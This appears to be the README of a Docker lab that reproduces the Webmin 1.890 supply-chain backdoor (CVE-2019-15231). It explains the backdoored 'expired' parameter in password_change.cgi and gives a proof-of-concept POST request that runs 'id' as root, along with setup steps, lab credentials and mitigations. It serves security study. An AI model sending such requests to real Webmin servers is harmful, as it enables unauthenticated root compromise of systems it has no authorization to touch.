# Webmin 1.890 — Remote Code Execution Lab

<p align="center">
  <img src="image/webmin.png" alt="Webmin RCE Lab Banner" width="100%">
</p>

<p align="center"><strong>Intentionally Vulnerable Webmin Environment</strong></p>

<p align="center">
  <img src="https://img.shields.io/badge/Webmin-1.890-red?style=for-the-badge" alt="Webmin">
  <img src="https://img.shields.io/badge/CVE-2019--15231-critical?style=for-the-badge" alt="CVE">
  <img src="https://img.shields.io/badge/Vulnerability-RCE-darkred?style=for-the-badge" alt="RCE">
  <img src="https://img.shields.io/badge/Docker-Lab-blue?style=for-the-badge&logo=docker" alt="Docker">
</p>

<p align="center">Cybersecurity Research | Linux | Docker | Web Exploitation</p>

---

## Overview

A Docker-based vulnerable environment running **Webmin 1.890**, built for cybersecurity research, penetration-testing practice, and vulnerability analysis.

This version contains a historical backdoor in its password-change functionality that allows unauthenticated remote command execution.

The lab provides an isolated environment for studying the vulnerability without installing the vulnerable software directly on your host machine.

> [!WARNING]
> This environment is intentionally vulnerable. It uses default credentials and can allow root-level command execution. Run it locally or in an isolated lab only. **Never expose it to the public internet.**

## Vulnerability Information

| Property           | Value                                |
| :------------------ | :------------------------------------ |
| Software            | Webmin                                |
| Version             | 1.890                                 |
| CVE                 | CVE-2019-15231                        |
| Vulnerability Type  | Backdoor / Remote Code Execution      |
| Authentication      | Not required for the vulnerable path  |
| Impact              | Arbitrary OS command execution        |
| Execution Context   | Root                                  |
| Endpoint            | `/password_change.cgi`                |
| Default Port        | `10000`                               |

## Technical Details

### Root Cause

The vulnerability originated from a malicious modification to the Webmin source code distributed in the 1.890 release.

According to Webmin's security advisory, its development build server was compromised, resulting in a modified `password_change.cgi` script being included in the distributed package — a textbook example of a **software supply-chain compromise**.

### Vulnerable Parameter

The affected endpoint is:

```text
/password_change.cgi
```

The backdoor passes the value of the `expired` parameter directly into a shell command via Perl's command-execution mechanism:

```perl
qx/$in{'expired'}/
```

This causes the supplied parameter value to be interpreted and executed as a shell command. For example:

```text
expired=id
```

would cause the `id` command to run in the context of the Webmin process. Because Webmin normally runs with root privileges, successful exploitation results in root-level command execution.

### Affected Versions

| Version        | Status                                                              |
| :-------------- | :-------------------------------------------------------------------- |
| 1.890           | Vulnerable by default                                                |
| 1.900 – 1.920   | Vulnerable, dependent on the expired-password feature being enabled |
| 1.930+          | Backdoor removed                                                     |

## Proof of Concept

A minimal HTTP request demonstrating the vulnerable parameter:

```http
POST /password_change.cgi HTTP/1.1
Host: 127.0.0.1:10000
User-Agent: Mozilla/5.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Connection: close

expired=id
```

### Expected Result

On a vulnerable installation, the backdoor executes the `expired` parameter as a shell command. The `id` command above is a basic execution test that identifies the account under which the command runs (root, in this case).

> **Note:** This is a simplified request for illustrating the vulnerable parameter. Captured browser requests may include additional headers or cookies. Never publish real session identifiers or authentication tokens.

## Installation & Setup

### Requirements

- Docker Engine
- Docker CLI
- Git

### 1. Clone the Repository

```bash
git clone https://github.com/the0x-pwn/webmin-v1.890.git
cd webmin-v1.890
```

### Project Structure

```text
webmin-v1.890/
├── Dockerfile
└── README.md
```

### 2. Build the Image

```bash
docker build -t webmin-1.890 -f Dockerfile .
```

The Dockerfile performs the following tasks:

- Uses Ubuntu 20.04 as the base image.
- Installs the required dependencies.
- Downloads `webmin_1.890_all.deb`.
- Installs Webmin 1.890.
- Configures the lab root password.
- Defines the Webmin startup command.

The downloaded package is temporarily stored at `/tmp/webmin.deb`.

### 3. Start the Container

The following command binds Webmin to localhost only:

```bash
docker run -d \
  --name webmin \
  -p 127.0.0.1:10000:10000 \
  webmin-1.890
```

### 4. Verify the Container

```bash
docker ps
docker logs webmin
```

### 5. Access Webmin

Open the following address in your browser:

```text
https://127.0.0.1:10000
```

**Default Credentials**

| Username | Password  |
| :-------- | :--------- |
| `root`    | `labpass` |

Your browser may show a certificate warning because the lab uses a local, self-signed HTTPS service — this is expected.

## Managing Credentials

### Change the Root Password

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root NEW_PASSWORD
```

Replace `NEW_PASSWORD` with your preferred password. Example:

```bash
docker exec -it webmin \
  /usr/share/webmin/changepass.pl \
  /etc/webmin root StrongPassword123
```

This changes the Webmin login password for the `root` account.

> **Note:** The `changepass.pl` utility changes passwords, not usernames. Additional Webmin users can be configured through Webmin's user and access-control settings.

## Docker Management

| Action            | Command                    |
| :----------------- | :--------------------------- |
| Stop               | `docker stop webmin`       |
| Start              | `docker start webmin`      |
| Restart            | `docker restart webmin`    |
| View logs          | `docker logs -f webmin`    |
| Remove container   | `docker rm -f webmin`      |
| Remove image       | `docker rmi webmin-1.890`  |

## Learning Objectives

This lab helps develop practical knowledge of:

- HTTP request analysis
- Parameter manipulation
- CGI application security
- OS command execution
- Unauthenticated remote code execution
- Linux root privileges
- Software supply-chain attacks
- Docker-based vulnerability reproduction
- Web security testing with Burp Suite and Caido

## Mitigation

For real Webmin installations:

1. Upgrade vulnerable installations to a fixed version (1.930+).
2. Obtain software only from trusted, official sources.
3. Restrict access to the Webmin management interface (e.g., firewall rules, VPN).
4. Avoid exposing port `10000` directly to the internet.
5. Monitor suspicious requests to `password_change.cgi`.
6. Investigate unexpected commands executed by Webmin processes.

## References

- [Official Webmin Security Advisory](https://webmin.com/security/)
- [Webmin Source Code](https://github.com/webmin/webmin)
- [Rapid7 — Webmin Backdoor Exploit](https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/linux/http/webmin_backdoor.md)
- [CVE-2019-15231 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-15231)

---

<p align="center"><strong>Built for Learning. Designed for Research.</strong></p>
<p align="center"><sub>Use responsibly. Only test systems you own or have explicit authorization to assess.</sub></p>
